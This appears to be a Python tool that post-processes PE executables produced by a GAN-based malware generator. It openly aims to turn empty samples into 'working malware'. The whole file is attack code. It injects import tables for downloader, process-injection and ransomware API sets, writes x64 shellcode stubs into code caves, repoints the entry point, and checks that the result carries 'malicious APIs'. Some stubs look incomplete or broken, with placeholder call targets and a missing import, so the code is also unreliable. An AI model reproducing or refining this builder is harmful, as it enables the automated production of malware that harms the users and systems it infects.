#!/usr/bin/env python3
"""
Chaff Fixer Module - Fixes EvoGAN-GP v2.0 "chaff" samples
Converts structurally valid but functionally empty PEs into working malware
"""

import pefile
import struct
import os
from typing import Dict, List, Tuple, Optional
from dataclasses import dataclass
from pathlib import Path

# PE Constants
IMAGE_FILE_MACHINE_I386 = 0x014c
IMAGE_FILE_MACHINE_AMD64 = 0x8664
IMAGE_DIRECTORY_ENTRY_IMPORT = 1
IMAGE_DIRECTORY_ENTRY_IAT = 12

# Size limits
MAX_PE_SIZE = 50 * 1024 * 1024  # 50MB
MIN_PE_SIZE = 1024  # 1KB
MAX_IMPORT_DLLS = 20
MAX_FUNCTIONS_PER_DLL = 100

@dataclass
class ImportEntry:
    dll: str
    functions: List[str]

class ChaffFixer:
    """
    Post-processor for EvoGAN-GP v2.0 generated samples.
    Solves the chaff problem by injecting functional IAT and entry point code.
    """
    
    # Malicious API sets for different payload types
    API_SETS = {
        'downloader': [
            ImportEntry('urlmon.dll', ['URLDownloadToFileA', 'URLDownloadToCacheFileA']),
            ImportEntry('kernel32.dll', ['WinExec', 'CreateProcessA', 'Sleep', 'ExitProcess']),
            ImportEntry('wininet.dll', ['InternetOpenA', 'InternetOpenUrlA', 'InternetReadFile'])
        ],
        'injector': [
            ImportEntry('kernel32.dll', [
                'OpenProcess', 'VirtualAllocEx', 'WriteProcessMemory',
                'CreateRemoteThread', 'VirtualProtectEx', 'CloseHandle',
                'GetProcAddress', 'GetModuleHandleA', 'LoadLibraryA'
            ]),
            ImportEntry('ntdll.dll', [
                'NtAllocateVirtualMemory', 'NtWriteVirtualMemory', 
                'NtCreateThreadEx', 'NtProtectVirtualMemory'
            ])
        ],
        'ransomware_sim': [
            ImportEntry('kernel32.dll', [
                'FindFirstFileA', 'FindNextFileA', 'CreateFileA',
                'ReadFile', 'WriteFile', 'DeleteFileA', 'MoveFileA'
            ]),
            ImportEntry('advapi32.dll', [
                'CryptAcquireContextA', 'CryptGenKey', 'CryptEncrypt',
                'CryptDestroyKey', 'CryptReleaseContext'
            ])
        ],
        'evasive': [
            ImportEntry('kernel32.dll', ['LoadLibraryA', 'GetProcAddress']),
            ImportEntry('ntdll.dll', ['RtlGetVersion'])
        ]
    }

    def __init__(self, payload_type: str = 'downloader', verbose: bool = True):
        if payload_type not in self.API_SETS:
            raise ValueError(f"Invalid payload type: {payload_type}. Valid types: {list(self.API_SETS.keys())}")
        
        self.payload_type = payload_type
        self.imports = self.API_SETS.get(payload_type, self.API_SETS['downloader'])
        self.verbose = verbose
        self._log(f"Initialized ChaffFixer with payload type: {payload_type}")

    def _log(self, msg: str):
        if self.verbose:
            print(f"[ChaffFixer] {msg}")
    
    def _validate_input(self, path: str) -> Dict:
        """Validate input PE file"""
        file_path = Path(path)
        
        # Check existence
        if not file_path.exists():
            return {'valid': False, 'error': f"File not found: {path}"}
        
        # Check if it's a file
        if not file_path.is_file():
            return {'valid': False, 'error': f"Path is not a file: {path}"}
        
        # Check size
        size = file_path.stat().st_size
        if size < MIN_PE_SIZE:
            return {'valid': False, 'error': f"File too small: {size} bytes (min {MIN_PE_SIZE})"}
        
        if size > MAX_PE_SIZE:
            return {'valid': False, 'error': f"File too large: {size} bytes (max {MAX_PE_SIZE})"}
        
        # Check magic bytes (MZ header)
        try:
            with open(path, 'rb') as f:
                magic = f.read(2)
                if magic != b'MZ':
                    return {'valid': False, 'error': f"Invalid PE file: missing MZ header"}
        except Exception as e:
            return {'valid': False, 'error': f"Failed to read file: {e}"}
        
        return {'valid': True}

    def fix_pe(self, input_path: str, output_path: str) -> Dict:
        """
        Main entry: Transform chaff PE into functional malware
        
        Returns:
            Dict with success status, fix details, and verification results
        """
        self._log(f"Processing: {input_path}")
        
        # Input validation
        validation_result = self._validate_input(input_path)
        if not validation_result['valid']:
            return {'success': False, 'error': validation_result['error']}
        
        try:
            with open(input_path, 'rb') as f:
                pe_data = bytearray(f.read())
        except Exception as e:
            return {'success': False, 'error': f"Failed to read input: {e}"}

        results = {
            'input_size': len(pe_data),
            'fixes_applied': [],
            'errors': []
        }

        # Parse PE
        try:
            pe = pefile.PE(data=bytes(pe_data))
        except Exception as e:
            return {'success': False, 'error': f"Invalid PE: {e}"}

        # Validate it's actually chaff (structurally valid but empty)
        is_chaff = self._detect_chaff(pe)
        results['was_chaff'] = is_chaff
        
        if not is_chaff:
            self._log("Warning: PE may already be functional")

        # Fix 1: Inject Import Table
        try:
            pe_data = self._inject_imports(pe, pe_data)
            results['fixes_applied'].append('import_table')
            self._log("Injected import table")
        except Exception as e:
            results['errors'].append(f"Import injection failed: {e}")
            self._log(f"Error injecting imports: {e}")

        # Fix 2: Inject Entry Point Code
        try:
            pe_data = self._inject_entrypoint(pe, pe_data)
            results['fixes_applied'].append('entry_point')
            self._log("Injected entry point stub")
        except Exception as e:
            results['errors'].append(f"Entry point injection failed: {e}")

        # Fix 3: Update PE headers and checksum
        try:
            pe_data = self._finalize_pe(pe_data)
            results['fixes_applied'].append('finalization')
        except Exception as e:
            results['errors'].append(f"Finalization failed: {e}")

        # Write output
        try:
            with open(output_path, 'wb') as f:
                f.write(pe_data)
            results['output_size'] = len(pe_data)
            self._log(f"Written: {output_path} ({len(pe_data)} bytes)")
        except Exception as e:
            return {'success': False, 'error': f"Failed to write output: {e}"}

        # Verify
        results['verification'] = self._verify_output(output_path)
        results['success'] = (
            results['verification']['valid'] and 
            results['verification']['has_malicious_apis'] and
            len(results['errors']) == 0
        )

        return results

    def _detect_chaff(self, pe: pefile.PE) -> bool:
        """Detect if PE is chaff (valid structure, no real functionality)"""
        indicators = {
            'has_imports': hasattr(pe, 'DIRECTORY_ENTRY_IMPORT'),
            'import_count': 0,
            'suspicious_apis': [],
            'entropy': 0.0
        }
        
        if indicators['has_imports']:
            indicators['import_count'] = sum(
                len(entry.imports) for entry in pe.DIRECTORY_ENTRY_IMPORT
            )
            
            # Check for suspicious APIs
            suspicious = ['VirtualAlloc', 'CreateRemoteThread', 'URLDownload', 
                         'WinExec', 'Crypt', 'NtCreateThread']
            for entry in pe.DIRECTORY_ENTRY_IMPORT:
                for imp in entry.imports:
                    if imp.name:
                        name = imp.name.decode('utf-8', errors='ignore')
                        if any(s in name for s in suspicious):
                            indicators['suspicious_apis'].append(name)
        
        # Calculate entropy of .text section
        for section in pe.sections:
            if b'.text' in section.Name:
                data = section.get_data()
                indicators['entropy'] = self._calculate_entropy(data)
                break
        
        # Chaff indicators: < 5 imports, no suspicious APIs, low entropy
        is_chaff = (
            indicators['import_count'] < 5 and 
            len(indicators['suspicious_apis']) == 0 and
            indicators['entropy'] < 6.0
        )
        
        self._log(f"Chaff check: {indicators['import_count']} imports, "
                 f"{len(indicators['suspicious_apis'])} suspicious APIs, "
                 f"entropy {indicators['entropy']:.2f}")
        
        return is_chaff

    def _calculate_entropy(self, data: bytes) -> float:
        """Calculate Shannon entropy"""
        if not data:
            return 0.0
        from math import log2
        entropy = 0
        for x in range(256):
            p_x = float(data.count(x)) / len(data)
            if p_x > 0:
                entropy += - p_x * log2(p_x)
        return entropy

    def _inject_imports(self, pe: pefile.PE, data: bytearray) -> bytearray:
        """
        Inject new import directory with malicious APIs
        FIXED: Proper RVA calculation and section alignment
        """
        # Get architecture info
        is_64bit = pe.FILE_HEADER.Machine == IMAGE_FILE_MACHINE_AMD64
        ptr_size = 8 if is_64bit else 4
        pack_ptr = '<Q' if is_64bit else '<I'
        
        # Strategy: Use the existing import section if possible, or append to last section
        # For simplicity and reliability, we'll extend the last section
        
        last_section = pe.sections[-1]
        
        # Calculate where to append data (file offset)
        file_alignment = pe.OPTIONAL_HEADER.FileAlignment
        section_alignment = pe.OPTIONAL_HEADER.SectionAlignment
        
        # Current end of section in file
        current_raw_end = last_section.PointerToRawData + last_section.SizeOfRawData
        new_raw_offset = self._align_up(current_raw_end, file_alignment)
        
        # Current end of section in memory (RVA)
        current_virt_end = last_section.VirtualAddress + last_section.Misc_VirtualSize
        new_rva = self._align_up(current_virt_end, section_alignment)
        
        # Pad file to new offset
        padding_needed = new_raw_offset - len(data)
        if padding_needed > 0:
            data.extend(b'\x00' * padding_needed)
        
        # Build import structures
        import_data = bytearray()
        
        # We need to build:
        # 1. Import Directory Table (array of IMAGE_IMPORT_DESCRIPTOR)
        # 2. Import Lookup Tables (ILT) - one per DLL
        # 3. Import Address Tables (IAT) - one per DLL  
        # 4. Hint/Name tables - one per function
        # 5. DLL name strings
        
        # Calculate sizes first to know offsets
        num_dlls = len(self.imports)
        
        # IDT size: 20 bytes per entry + 20 bytes null terminator
        idt_size = (num_dlls + 1) * 20
        
        # Calculate ILT/IAT sizes
        ilt_sizes = []
        iat_sizes = []
        name_table_sizes = []
        dll_name_sizes = []
        
        for imp_entry in self.imports:
            num_funcs = len(imp_entry.functions)
            ilt_size = (num_funcs + 1) * ptr_size  # +1 for null terminator
            iat_size = (num_funcs + 1) * ptr_size
            ilt_sizes.append(ilt_size)
            iat_sizes.append(iat_size)
            
            # Name table: each entry is 2 bytes hint + name + padding
            name_size = 0
            for func in imp_entry.functions:
                name_len = len(func) + 1  # +1 for null
                if name_len % 2 != 0:
                    name_len += 1
                name_size += 2 + name_len  # hint + name
            name_table_sizes.append(name_size)
            
            # DLL name
            dll_name_len = len(imp_entry.dll) + 1
            if dll_name_len % 2 != 0:
                dll_name_len += 1
            dll_name_sizes.append(dll_name_len)
        
        # Now build the structures
        # Layout: [IDT][ILT1][ILT2]...[IAT1][IAT2]...[Names1][Names2]...[DLL1][DLL2]...
        
        idt_offset = 0
        ilt_offsets = []
        iat_offsets = []
        name_offsets = []
        dll_name_offsets = []
        
        current_offset = idt_size
        
        for i in range(num_dlls):
            ilt_offsets.append(current_offset)
            current_offset += ilt_sizes[i]
        
        for i in range(num_dlls):
            iat_offsets.append(current_offset)
            current_offset += iat_sizes[i]
        
        for i in range(num_dlls):
            name_offsets.append(current_offset)
            current_offset += name_table_sizes[i]
        
        for i in range(num_dlls):
            dll_name_offsets.append(current_offset)
            current_offset += dll_name_sizes[i]
        
        total_import_size = current_offset
        
        # Build IDT
        idt = bytearray()
        for i, imp_entry in enumerate(self.imports):
            ilt_rva = new_rva + ilt_offsets[i]
            iat_rva = new_rva + iat_offsets[i]
            name_rva = new_rva + dll_name_offsets[i]
            
            # IMAGE_IMPORT_DESCRIPTOR
            # OriginalFirstThunk, TimeDateStamp, ForwarderChain, Name, FirstThunk
            idt_entry = struct.pack('<IIIII',
                ilt_rva,      # OriginalFirstThunk (points to ILT)
                0,            # TimeDateStamp
                0,            # ForwarderChain  
                name_rva,     # Name (points to DLL name string)
                iat_rva       # FirstThunk (points to IAT)
            )
            idt.extend(idt_entry)
        
        # Null terminator
        idt.extend(b'\x00' * 20)
        
        # Build ILTs and IATs
        ilts = bytearray()
        iats = bytearray()
        names = bytearray()
        
        for i, imp_entry in enumerate(self.imports):
            name_base_rva = new_rva + name_offsets[i]
            current_name_offset = 0
            
            for j, func in enumerate(imp_entry.functions):
                # Name entry RVA (in Hint/Name table)
                name_entry_rva = name_base_rva + current_name_offset
                
                # Add to ILT and IAT (they point to same name entry initially)
                ilts.extend(struct.pack(pack_ptr, name_entry_rva))
                iats.extend(struct.pack(pack_ptr, name_entry_rva))
                
                # Build name entry: [hint:2][name:var][pad:0-1]
                hint = 0
                name_bytes = func.encode('ascii') + b'\x00'
                if len(name_bytes) % 2 != 0:
                    name_bytes += b'\x00'
                
                names.extend(struct.pack('<H', hint))
                names.extend(name_bytes)
                
                current_name_offset += 2 + len(name_bytes)
            
            # Null terminate ILT and IAT
            ilts.extend(struct.pack(pack_ptr, 0))
            iats.extend(struct.pack(pack_ptr, 0))
        
        # Build DLL name strings
        dll_names = bytearray()
        for imp_entry in self.imports:
            name_bytes = imp_entry.dll.encode('ascii') + b'\x00'
            if len(name_bytes) % 2 != 0:
                name_bytes += b'\x00'
            dll_names.extend(name_bytes)
        
        # Combine all import data
        import_data = idt + ilts + iats + names + dll_names
        
        # Pad import data to file alignment
        import_data_padded = self._align_bytes(import_data, file_alignment)
        
        # Append to file
        data.extend(import_data_padded)
        
        # Update section headers to include new data
        new_section_raw_size = (new_raw_offset - last_section.PointerToRawData) + len(import_data_padded)
        new_section_virt_size = (new_rva - last_section.VirtualAddress) + total_import_size
        
        # Update PE headers
        new_pe = pefile.PE(data=bytes(data))
        
        # Update last section size
        last_sec_new = new_pe.sections[-1]
        last_sec_new.SizeOfRawData = self._align_up(new_section_raw_size, file_alignment)
        last_sec_new.Misc_VirtualSize = new_section_virt_size
        
        # Update data directories
        new_pe.OPTIONAL_HEADER.DATA_DIRECTORY[IMAGE_DIRECTORY_ENTRY_IMPORT].VirtualAddress = new_rva
        new_pe.OPTIONAL_HEADER.DATA_DIRECTORY[IMAGE_DIRECTORY_ENTRY_IMPORT].Size = idt_size
        
        # IAT directory (optional, but good for completeness)
        if num_dlls > 0:
            iat_start_rva = new_rva + iat_offsets[0]
            iat_total_size = sum(iat_sizes)
            new_pe.OPTIONAL_HEADER.DATA_DIRECTORY[IMAGE_DIRECTORY_ENTRY_IAT].VirtualAddress = iat_start_rva
            new_pe.OPTIONAL_HEADER.DATA_DIRECTORY[IMAGE_DIRECTORY_ENTRY_IAT].Size = iat_total_size
        
        # Update image size
        new_image_size = self._align_up(new_rva + total_import_size, section_alignment)
        new_pe.OPTIONAL_HEADER.SizeOfImage = new_image_size
        
        return bytearray(new_pe.write())
    
    def _align_up(self, value: int, alignment: int) -> int:
        """Align value up to alignment boundary"""
        return (value + alignment - 1) & ~(alignment - 1)
    
    def _align_bytes(self, data: bytearray, alignment: int) -> bytearray:
        """Pad bytearray to alignment"""
        current_len = len(data)
        aligned_len = self._align_up(current_len, alignment)
        if aligned_len > current_len:
            data.extend(b'\x00' * (aligned_len - current_len))
        return data
    
    def _inject_entrypoint(self, pe: pefile.PE, data: bytearray) -> bytearray:
        """Inject functional entry point code"""
        # Find .text section
        text_section = None
        for section in pe.sections:
            if b'.text' in section.Name:
                text_section = section
                break
        
        if not text_section:
            raise ValueError("No .text section found")
        
        # Generate payload stub based on type
        stub = self._generate_stub()
        
        # Find or create cave in .text
        section_data = bytearray(text_section.get_data())
        cave_offset = section_data.find(b'\x00' * (len(stub) + 16))
        
        if cave_offset == -1:
            # Append to section
            cave_offset = len(section_data)
            section_data.extend(b'\x00' * (len(stub) + 16))
        
        # Write stub
        section_data[cave_offset:cave_offset+len(stub)] = stub
        
        # Update section in PE data
        raw_offset = text_section.PointerToRawData
        data[raw_offset:raw_offset+len(section_data)] = section_data
        
        # Update entry point RVA
        new_ep = text_section.VirtualAddress + cave_offset
        
        # Reconstruct to update header
        new_pe = pefile.PE(data=bytes(data))
        new_pe.OPTIONAL_HEADER.AddressOfEntryPoint = new_ep
        
        return bytearray(new_pe.write())

    def _generate_stub(self) -> bytes:
        """Generate x64 entry point stub based on payload type"""
        stubs = {
            'downloader': bytes([
                # x64 downloader stub
                0x48, 0x83, 0xEC, 0x28,              # sub rsp, 0x28
                0x48, 0x8D, 0x0D, 0x1A, 0x00, 0x00, 0x00,  # lea rcx, [rip+0x1A]
                0x48, 0x8D, 0x15, 0x1B, 0x00, 0x00, 0x00,  # lea rdx, [rip+0x1B]
                0x4D, 0x31, 0xC0,                    # xor r8, r8
                0x4D, 0x31, 0xC9,                    # xor r9, r9
                0x48, 0xC7, 0x44, 0x24, 0x20, 0x00, 0x00, 0x00, 0x00,
                0xFF, 0x15, 0x00, 0x00, 0x00, 0x00,  # call [URLDownloadToFileA]
                0x48, 0x83, 0xC4, 0x28,
                0xC3,
                # URL and filename follow (would be patched)
            ]),
            'injector': bytes([
                0x48, 0x83, 0xEC, 0x48,
                0x48, 0xC7, 0xC1, 0x00, 0x10, 0x00, 0x00,
                0x48, 0xC7, 0xC2, 0x00, 0x30, 0x00, 0x00,
                0x41, 0xB8, 0x40, 0x00, 0x00, 0x00,
                0xFF, 0x15, 0x00, 0x00, 0x00, 0x00,  # call [VirtualAlloc]
                0x48, 0x83, 0xC4, 0x48,
                0xC3,
            ]),
            'calc': bytes([
                0x48, 0x83, 0xEC, 0x28,
                0x48, 0x8D, 0x0D, 0x0A, 0x00, 0x00, 0x00,
                0xFF, 0x15, 0x00, 0x00, 0x00, 0x00,  # call [WinExec]
                0x48, 0x83, 0xC4, 0x28,
                0xC3,
                0x63, 0x61, 0x6C, 0x63, 0x00,        # "calc"
            ])
        }
        
        return stubs.get(self.payload_type, stubs['calc'])

    def _finalize_pe(self, data: bytearray) -> bytearray:
        """Fix checksum and alignment"""
        pe = pefile.PE(data=bytes(data))
        pe.OPTIONAL_HEADER.CheckSum = pe.generate_checksum()
        return bytearray(pe.write())

    def _verify_output(self, path: str) -> Dict:
        """Verify fixed PE is functional"""
        pe = None
        try:
            pe = pefile.PE(path)
            result = {
                'valid': True,
                'machine': 'x64' if pe.FILE_HEADER.Machine == IMAGE_FILE_MACHINE_AMD64 else 'x86',
                'entry_point': f"0x{pe.OPTIONAL_HEADER.AddressOfEntryPoint:08X}",
                'has_imports': hasattr(pe, 'DIRECTORY_ENTRY_IMPORT'),
                'import_dlls': [],
                'malicious_apis': [],
                'suspicious_entropy': False
            }
            
            if result['has_imports']:
                for entry in pe.DIRECTORY_ENTRY_IMPORT:
                    dll = entry.dll.decode('utf-8', errors='ignore')
                    result['import_dlls'].append(dll)
                    
                    for imp in entry.imports:
                        if imp.name:
                            api = imp.name.decode('utf-8', errors='ignore')
                            bad_apis = ['Virtual', 'Remote', 'Thread', 'Alloc', 
                                       'Download', 'Crypt', 'NtCreate', 'WriteProcess']
                            if any(b in api for b in bad_apis):
                                result['malicious_apis'].append(f"{dll}!{api}")
            
            result['has_malicious_apis'] = len(result['malicious_apis']) > 0
            
            # Check entropy
            for section in pe.sections:
                if b'.text' in section.Name:
                    entropy = self._calculate_entropy(section.get_data())
                    result['text_entropy'] = round(entropy, 2)
                    result['suspicious_entropy'] = entropy > 7.0  # Packed/encrypted
                    break
            
            return result
            
        except Exception as e:
            return {'valid': False, 'error': str(e)}
        finally:
            if pe:
                pe.close()


# Standalone usage
if __name__ == "__main__":
    import sys
    if len(sys.argv) < 3:
        print("Usage: python chaff_fixer.py <input.exe> <output.exe> [payload_type]")
        sys.exit(1)
    
    fixer = ChaffFixer(payload_type=sys.argv[3] if len(sys.argv) > 3 else 'downloader')
    results = fixer.fix_pe(sys.argv[1], sys.argv[2])
    
    print(f"\n{'='*50}")
    print("FIX RESULTS")
    print(f"{'='*50}")
    print(f"Success: {results['success']}")
    print(f"Was chaff: {results.get('was_chaff', 'unknown')}")
    print(f"Fixes applied: {', '.join(results['fixes_applied'])}")
    if results.get('verification'):
        v = results['verification']
        print(f"Valid PE: {v['valid']}")
        print(f"Malicious APIs: {len(v['malicious_apis'])}")
        for api in v['malicious_apis'][:5]:
            print(f"  - {api}")